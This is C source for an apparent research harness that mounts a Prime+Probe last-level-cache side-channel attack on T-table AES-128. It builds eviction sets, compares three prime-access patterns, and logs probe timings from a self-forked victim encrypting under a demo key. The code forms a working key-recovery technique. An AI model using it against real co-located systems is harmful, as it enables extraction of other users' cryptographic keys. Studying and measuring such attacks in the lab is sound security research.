// Prime+Probe key-recovery attack on T-table AES-128, with three
// interchangeable Prime-step presets (see "Prime-pattern presets" below):
// a flat sweep, a CacheBlitz-discovered non-monotonic access pattern, and
// a PrimeTime-generated pattern that interleaves congruent addresses with
// repeated touches of evset[0]. Select via argv[3]
// ("sweep" | "cacheblitz" | "primetime", default "cacheblitz"). None of
// these presets ever touch the real target/scope address directly during
// Prime -- see the note above PRIME_SEQ_S0 for why an earlier version of
// "primetime" that did so was removed.
//
// For each key byte k_i (i=0..15) we monitor the 16 cache lines of
// Te_{i mod 4} (one line per possible high nibble M of s_i = p_i ^ k_i,
// since each 64B line holds 16 4-byte table entries). For every line we
// build a real eviction set against the victim's actual Te_j table
// address (via ps_evset, the same LLC eviction-set construction
// CacheBlitz/CacheControl uses), then Prime it with the selected preset.
//
// Attack loop per trace, run separately for each of the 16 candidate
// nibbles M (one dedicated prime/trigger/probe round per set -- see the
// note at the M-loop below for why sets cannot be batched):
//   1. Prime  - replay the selected pattern over the eviction set for
//               line (j, M)
//   2. Trigger - victim (R2) encrypts one attacker-known plaintext byte
//   3. Probe  - time accesses to the evset; slow = victim evicted our
//               line = victim's AES touched a congruent Te_j[M] address in
//               round 1 (with high but not certain probability - see the
//               distinguisher in analyze.py)
//
// This is Prime+PROBE, not Prime+Scope: we take one probe measurement
// (over the whole set) per trace and get a binary hit/miss -- no fixed L1
// scope line repeatedly re-probed for cycle-level eviction timing.

#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <unistd.h>

#include "attack_config.h"
#include "memory_utils.h"
#include "misc_utils.h"
#include "cache_utils.h"
#include "list/list_utils.h"
#include "aes_tables.h"
#include "victim.h"

void configure_thresholds(uint64_t, int*, int*, int*, int*);

// These globals satisfy externs pulled in transitively from CacheControl's
// evsets/evset_construct.c (test_eviction_set_creation, unused here but
// compiled as part of that translation unit) and thresholds macros.
// evict_mem is the actual guess pool used by ps_evset()/build_evset_array().
// synchronization/synchronization_params are NOT decorative: thresholds.c's
// configure_thresholds() uses HELPER_READ_ACCESS(), which busy-waits on a
// separate helper process to service reads via these two words (see
// macros.h). They must be mmap'd MAP_SHARED and a helper process (below)
// must be alive and spinning on them before configure_thresholds() runs.
volatile uint64_t *shared_mem;
volatile uint64_t *synchronization;
volatile uint64_t *synchronization_params;
uint64_t          *evict_mem;

// Services HELPER_READ_ACCESS()/KILL_HELPER() requests during threshold
// calibration (mirrors CacheControl main.c's helper_loop). Must be forked
// before configure_thresholds() and killed right after. Also dies with the
// parent (see PR_SET_PDEATHSIG note at the victim fork site) in case the
// attacker is killed mid-calibration.
static void calibration_helper_loop(void) {
  prctl(PR_SET_PDEATHSIG, SIGKILL);
  while (1) {
    if (*synchronization == (uint64_t)-1) break;
    if (*synchronization == 99) { *synchronization = 0; break; }
    if (*synchronization == 1) {
      memread((void *)*synchronization_params);
      asm volatile("mfence\n\tlfence\n\t");
      *synchronization = 0;
    }
  }
  _exit(0);
}

// Build an eviction set of congruent addresses for `target_addr`
// (n = initial guess-pool draw per round, per Algorithm 2 in PrimeScope).
// Returns a flat array (caller frees) and its length.
static uint64_t *build_evset_array(uint64_t target_addr, int n, int thrDET, int *out_len) {
  Elem *evsetList = NULL;
#if PREMAP_PAGES == 1
  ps_evset_premap(evict_mem);
#endif
  // max_retry raised from 25 to 2000: a single ps_evset() attempt is cheap
  // (sub-millisecond), but transient construction failures occur in bursts
  // ("bad windows" of cache noise). With 256 sets built per full run, a
  // per-set failure aborts the entire (possibly multi-minute) run, so we
  // ride through bad windows with many more retries rather than giving up.
  int attempt = 0, max_retry = 2000;
retry:
  if (PS_SUCCESS != ps_evset(&evsetList, (char*)target_addr, n, evict_mem,
                              HUGE_PAGES_AVAILABLE, thrDET)) {
    if (++attempt < max_retry) { evsetList = NULL; goto retry; }
    return NULL;
  }
  int len = list_length(evsetList);
  uint64_t *arr = malloc(len * sizeof(uint64_t));
  list_to_array(evsetList, arr);
  *out_len = len;
  return arr;
}

// ─────────────────────────────────────────────────────────────────────────
// Prime-pattern presets
//
// Three interchangeable strategies for the Prime step, selectable via
// argv[3] ("sweep" | "cacheblitz" | "primetime", default "cacheblitz").
// All operate ONLY on the LLC_WAYS(=16)-address eviction set per monitored
// line -- none of these touch the real target/scope address directly.
//
// NOTE: an earlier version of "primetime" had its repeat-visit slots
// (PRIME_SEQ_S0 below) access the real target address (&Te_j[16*M])
// directly instead of evset[0]. That variant was measured to perform far
// worse as a distinguisher (recovered as few as 3/16 key nibbles at 300
// traces/nibble, vs 12-16/16 for the evset[0] version at the same trace
// count) because directly re-priming the true target address pushes every
// candidate nibble's hit rate up near 100% almost uniformly, destroying
// the differential signal Prime+Probe depends on. That variant has been
// removed; "primetime" now always means the evset[0] version.

typedef enum { PRIME_SWEEP, PRIME_CACHEBLITZ, PRIME_PRIMETIME } prime_style_t;

// Sentinel marking the repeat-visit slots in PRIMETIME_SEQ (transcribed as
// index "20" -- one past the last real evset[] index, 0..15 -- in the raw
// PrimeTime-style sequence this preset is transcribed from, where it stood
// for the scope/target line). Mapped to evset[0] rather than the real
// target address -- see note above.
#define PRIME_SEQ_S0 (-1)

// CacheBlitz-discovered R1 prime pattern (index sequence into a 16-address
// eviction set, LLC_WAYS=16). Unlike a flat 0..15 sweep, this revisits
// some indices (2 three times; 6 and 14 twice) in a non-monotonic order --
// an RL-learned reinforcement pattern rather than a naive single pass.
static const int CACHEBLITZ_SEQ[] = {
  3, 13, 14, 9, 5, 6, 8, 2, 0, 15, 4, 1, 2, 11, 6, 7, 10, 12, 2, 14
};
#define CACHEBLITZ_SEQ_LEN (int)(sizeof(CACHEBLITZ_SEQ) / sizeof(CACHEBLITZ_SEQ[0]))

// PrimeTime-generated pattern: groups of 4 congruent addresses interleaved
// with repeated touches of evset[0] (PRIME_SEQ_S0, transcribed from index
// "20" in the original sequence), the whole 40-access block repeated twice.
static const int PRIMETIME_SEQ[] = {
  0, PRIME_SEQ_S0, 1, PRIME_SEQ_S0, 2, 3, 0, 1, 2, 3,
  4, PRIME_SEQ_S0, 5, PRIME_SEQ_S0, 6, 7, 4, 5, 6, 7,
  8, PRIME_SEQ_S0, 9, PRIME_SEQ_S0, 10, 11, 8, 9, 10, 11,
  12, PRIME_SEQ_S0, 13, PRIME_SEQ_S0, 14, 15, 12, 13, 14, 15,
  0, PRIME_SEQ_S0, 1, PRIME_SEQ_S0, 2, 3, 0, 1, 2, 3,
  4, PRIME_SEQ_S0, 5, PRIME_SEQ_S0, 6, 7, 4, 5, 6, 7,
  8, PRIME_SEQ_S0, 9, PRIME_SEQ_S0, 10, 11, 8, 9, 10, 11,
  12, PRIME_SEQ_S0, 13, PRIME_SEQ_S0, 14, 15, 12, 13, 14, 15
};
#define PRIMETIME_SEQ_LEN (int)(sizeof(PRIMETIME_SEQ) / sizeof(PRIMETIME_SEQ[0]))

static prime_style_t g_prime_style = PRIME_CACHEBLITZ;

static void prime(uint64_t *evset, int len, uint64_t target_addr) {
  (void)target_addr; // no preset touches the real target address directly
  switch (g_prime_style) {
    case PRIME_SWEEP:
      for (int i = 0; i < len; i++) maccess((void *)evset[i]);
      break;
    case PRIME_CACHEBLITZ:
      for (int i = 0; i < CACHEBLITZ_SEQ_LEN; i++) {
        int idx = CACHEBLITZ_SEQ[i];
        if (idx < len) maccess((void *)evset[idx]);
      }
      break;
    case PRIME_PRIMETIME:
      for (int i = 0; i < PRIMETIME_SEQ_LEN; i++) {
        int idx = PRIMETIME_SEQ[i];
        if (idx == PRIME_SEQ_S0) maccess((void *)evset[0]);
        else if (idx < len)      maccess((void *)evset[idx]);
      }
      break;
  }
}

// Probe: re-access every element of the evset and time it. The victim's
// single AES table access evicts at most one line from our set, so we
// must scan the whole set (unordered traversal, as in PrimeScope's
// windowless Prime+Probe Probe pattern) -- probing only one fixed element
// would miss the eviction with probability ~(1 - 1/len).
// Returns 1 (hit = victim evicted us) if ANY probed access is slow.
static int probe_is_hit(uint64_t *evset, int len, int thr_llc) {
  int evicted = 0;
  for (int i = 0; i < len; i++) {
    int lat = time_mread((void *)evset[i]);
    if (lat >= thr_llc) evicted = 1;
  }
  return evicted;
}

static prime_style_t parse_prime_style(const char *s) {
  if (!s || strcmp(s, "cacheblitz") == 0) return PRIME_CACHEBLITZ;
  if (strcmp(s, "sweep") == 0)            return PRIME_SWEEP;
  if (strcmp(s, "primetime") == 0)        return PRIME_PRIMETIME;
  fprintf(stderr, "Unknown prime style '%s' "
                   "(expected sweep|cacheblitz|primetime), "
                   "defaulting to cacheblitz\n", s);
  return PRIME_CACHEBLITZ;
}

int main(int argc, char **argv) {
  int traces_per_key_byte = (argc > 1) ? atoi(argv[1]) : 2000;
  const char *out_path    = (argc > 2) ? argv[2] : "traces.csv";
  g_prime_style            = parse_prime_style(argc > 3 ? argv[3] : NULL);
  fprintf(stderr, "Prime style: %s\n",
          g_prime_style == PRIME_SWEEP ? "sweep" :
          g_prime_style == PRIME_CACHEBLITZ ? "cacheblitz" : "primetime");

  // Default demo key. Overridable via argv[4] (32 hex chars) so the harness
  // can sweep many INDEPENDENT keys without recompiling (reviewer concern F:
  // "report whether runs use independent keys"). The attacker process does
  // NOT get access to this value or to rk[]; it is only printed at the end
  // for grading the recovered nibbles.
  uint8_t secret_key[16] = {
    0x2b,0x7e,0x15,0x16,0x28,0xae,0xd2,0xa6,
    0xab,0xf7,0x15,0x88,0x09,0xcf,0x4f,0x3c
  };
  if (argc > 4 && argv[4] && strlen(argv[4]) == 32) {
    for (int b = 0; b < 16; b++) {
      unsigned v; sscanf(argv[4] + 2*b, "%2x", &v); secret_key[b] = (uint8_t)v;
    }
  }
  // Optional explicit RNG seed (argv[5]) for reproducible, independent runs;
  // otherwise seed from wall-clock time as before. The seed controls the
  // plaintext stream only; eviction sets are rebuilt fresh regardless, so
  // each run still has an independently constructed eviction set.
  unsigned rng_seed = (argc > 5 && argv[5]) ? (unsigned)strtoul(argv[5], NULL, 10)
                                            : (unsigned)time(NULL);

  // Shared control block for attacker<->victim synchronization.
  victim_ctrl_t *ctrl = mmap(NULL, sizeof(*ctrl), PROT_READ|PROT_WRITE,
                             MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  memset((void*)ctrl, 0, sizeof(*ctrl));

  // AES tables live in ONE shared mapping. Both attacker and victim use
  // pointers into this exact region, so eviction sets the attacker builds
  // against Te[j][...] are guaranteed to be addresses the victim actually
  // dereferences (not a private per-process copy at a different address).
  size_t tbl_bytes = 256 * sizeof(uint32_t);
  uint8_t  *Sbox = mmap(NULL, 256,          PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  uint32_t *Te0  = mmap(NULL, tbl_bytes,    PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  uint32_t *Te1  = mmap(NULL, tbl_bytes,    PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  uint32_t *Te2  = mmap(NULL, tbl_bytes,    PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  uint32_t *Te3  = mmap(NULL, tbl_bytes,    PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  aes128_build_tables(Sbox, Te0, Te1, Te2, Te3);
  uint32_t *Tej[4] = { Te0, Te1, Te2, Te3 };

  // Round key: private to the victim, computed AFTER fork in the child so
  // it never touches shared memory or the attacker's address space.

  // evict_mem pool (guess pool for eviction set construction).
  if (mem_map_shared(&evict_mem, EVICT_LLC_SIZE, HUGE_PAGES_AVAILABLE) != 0) {
    fprintf(stderr, "Failed to map evict_mem\n"); return 1;
  }

  // synchronization/synchronization_params must be mmap'd MAP_SHARED before
  // anyone forks, since HELPER_READ_ACCESS() (used by configure_thresholds)
  // dereferences them across processes.
  if (var_map_shared(&synchronization) != 0 ||
      var_map_shared(&synchronization_params) != 0) {
    fprintf(stderr, "Failed to map synchronization vars\n"); return 1;
  }
  *synchronization = 0;
  *synchronization_params = 0;

  // Short-lived helper process: only needed to service threshold
  // calibration (mirrors CacheControl main.c's fork/kill-after-calibration
  // pattern), then killed before the real AES victim is forked.
  pid_t helper_pid = fork();
  if (helper_pid == 0) calibration_helper_loop();

  set_core(ATTACKER_CORE, "Attacker (R1)");

  int thrL1, thrLLC, thrRAM, thrDET;
  uint64_t calib_target = (uint64_t)&Te0[0];
  configure_thresholds(calib_target, &thrL1, &thrLLC, &thrRAM, &thrDET);
  fprintf(stderr, "Thresholds: L1=%d LLC=%d RAM=%d DET=%d\n", thrL1, thrLLC, thrRAM, thrDET);

  *synchronization = 99;
  while (*synchronization == 99);
  waitpid(helper_pid, NULL, 0);

  pid_t attacker_pid_before_fork = getpid();
  pid_t victim_pid = fork();
  if (victim_pid == 0) {
    // If the attacker dies without reaching the normal ctrl->cmd=2 +
    // waitpid() shutdown below (crash, kill -9, timeout, ^C), the kernel
    // kills this process too instead of leaving it orphaned and spinning
    // on VICTIM_CORE forever (observed in practice: an interrupted run
    // left a victim process running for over a day). PR_SET_PDEATHSIG is
    // racy if the parent dies between fork() and this call landing, so
    // also check the parent didn't already change (i.e. die + get reaped,
    // PID reused as our new ppid) before doing any real work.
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() != attacker_pid_before_fork) _exit(0);

    uint32_t rk[44];
    aes128_key_expand(secret_key, Sbox, rk);
    memset(secret_key, 0, sizeof(secret_key)); // scrub the victim's copy
    victim_main(ctrl, rk, Sbox, Te0, Te1, Te2, Te3);
    _exit(0);
  }

  FILE *out = fopen(out_path, "w");
  if (!out) { perror(out_path); return 1; }
  fprintf(out, "key_byte,table,nibble,plaintext_byte,hit\n");

  srand(rng_seed);
  fprintf(stderr, "RNG seed: %u\n", rng_seed);

  // For each key byte, monitor all 16 candidate lines of Te_{i%4}.
  // Each Te_j line M covers table entries [16*M, 16*M+16), i.e. all s_i
  // whose top nibble is M (4-byte entries, 64B lines -> 16 entries/line).
  for (int i = 0; i < 16; i++) {
    int j = i % 4;
    fprintf(stderr, "\n=== Key byte %d (Te%d) ===\n", i, j);

    uint64_t *evsets[16]; int evlen[16]; uint64_t targets[16];
    for (int M = 0; M < 16; M++) {
      targets[M] = (uint64_t)&Tej[j][16 * M];
      // LLC_WAYS, not an oversized pool: priming N congruent addresses can
      // only keep min(N, LLC_WAYS) of them cache-resident afterward (they
      // all map to the same set), so requesting N > LLC_WAYS guarantees
      // some prime'd addresses are self-evicted by the prime loop itself
      // -- which would make probe_is_hit() report "evicted" on every
      // trial regardless of victim activity (confirmed empirically: with
      // N=24 on a 16-way LLC, hit rate was 100% even with the victim doing
      // nothing at all).
      evsets[M] = build_evset_array(targets[M], LLC_WAYS, thrDET, &evlen[M]);
      if (!evsets[M]) { fprintf(stderr, "evset build failed j=%d M=%d\n", j, M); return 1; }
    }

    // One prime-trigger-probe round PER monitored set, not one round
    // shared across all 16 sets. Priming/probing all 16 sets in a single
    // shared window means ~16*evlen accesses (plus a full AES call)
    // separate a given set's Prime from its Probe -- enough unrelated LLC
    // traffic to self-evict the set with ~100% probability regardless of
    // the victim (verified empirically: false-positive rate goes from ~1%
    // for an isolated set to 100% once 16 sets are interleaved). Keeping
    // each set's window to exactly one Prime + one victim call + one Probe
    // keeps the false-positive floor low, at the cost of 16x more victim
    // encryptions overall.
    for (int M = 0; M < 16; M++) {
      for (int t = 0; t < traces_per_key_byte; t++) {
        uint8_t p_i = (uint8_t)(rand() & 0xff);

        prime(evsets[M], evlen[M], targets[M]);

        // Trigger one real AES encryption. Only p_i is fixed/known to the
        // attacker for this trace; the other 15 bytes are randomized
        // (known-plaintext model, not chosen-plaintext-block).
        uint8_t pt[16];
        for (int b = 0; b < 16; b++) pt[b] = (uint8_t)(rand() & 0xff);
        pt[i] = p_i;
        memcpy((void *)ctrl->plaintext, pt, 16);
        asm volatile("mfence\n\tlfence\n\t");
        ctrl->cmd = 1;
        while (ctrl->cmd != 0) { /* spin until victim finishes */ }

        int hit = probe_is_hit(evsets[M], evlen[M], thrLLC);
        fprintf(out, "%d,%d,%d,%d,%d\n", i, j, M, p_i, hit);
      }
    }

    for (int M = 0; M < 16; M++) free(evsets[M]);
  }

  fclose(out);

  ctrl->cmd = 2;
  waitpid(victim_pid, NULL, 0);

  fprintf(stderr, "\nDone. Traces written to %s\n", out_path);
  fprintf(stderr, "Ground-truth key (for grading only): ");
  for (int b = 0; b < 16; b++) fprintf(stderr, "%02x", secret_key[b]);
  fprintf(stderr, "\n");

  return 0;
}
